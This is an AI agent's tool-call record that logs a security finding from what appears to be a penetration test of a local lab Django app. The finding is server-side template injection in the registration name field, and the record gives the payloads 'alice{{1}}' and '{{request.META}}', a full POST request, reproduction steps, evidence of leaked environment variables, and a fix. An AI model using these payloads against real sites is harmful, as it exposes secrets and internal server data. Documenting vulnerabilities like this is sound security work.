# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"注册 step1 name 提交 alice{{1}}，step3 响应 \u003cscript\u003ealert(\"Hello alice1. ...\");\u003c/script\u003e；{{7}}→7、{{request.META.PWD}}→/app、{{request.META}} 全量 dump 泄露环境变量与 WSGI 内部对象。","parameter":"name","payload":"alice{{1}} / {{request.META}}","reproduction":"POST /accounts/register/step1/（name=alice{{1}}\u0026password=password12345，配对 CSRF token），随后 GET /accounts/register/step3/（同一 session），响应尾部动态 script 中模板已被求值。","request":"POST /accounts/register/step1/ HTTP/1.1\r\nHost: 127.0.0.1:32854\r\nContent-Type: application/x-www-form-urlencoded\r\nCookie: csrftoken=...\r\n\r\ncsrfmiddlewaretoken=...\u0026name=alice{{1}}\u0026password=password12345","response":"\u003cscript\u003ealert(\"Hello alice1. Just Now up to 50% OFF \")\u003c/script\u003e","severity":"high","solution":"不将用户输入作为 Django 模板字符串渲染；改用纯文本输出或固定模板+变量传递，并过滤 {{ }}/{% %} 序列。","summary":"多步注册流程将用户提交的 name 直接作为 Django 模板字符串渲染进 step3 页面的动态 \u003cscript\u003ealert(...)\u003c/script\u003e，确认 Django 模板注入：变量求值与属性链访问均生效，可泄露 request.META 全量环境变量、session 对象、user 属性；{% %} 标签被 \"%\" 黑名单拦截，无法直接 RCE。","target":"http://127.0.0.1:32854/accounts/register/step1/","title":"Django SSTI 模板注入（注册 name 字段）/ Django Server-Side Template Injection via registration name","type":"rce"}}
```

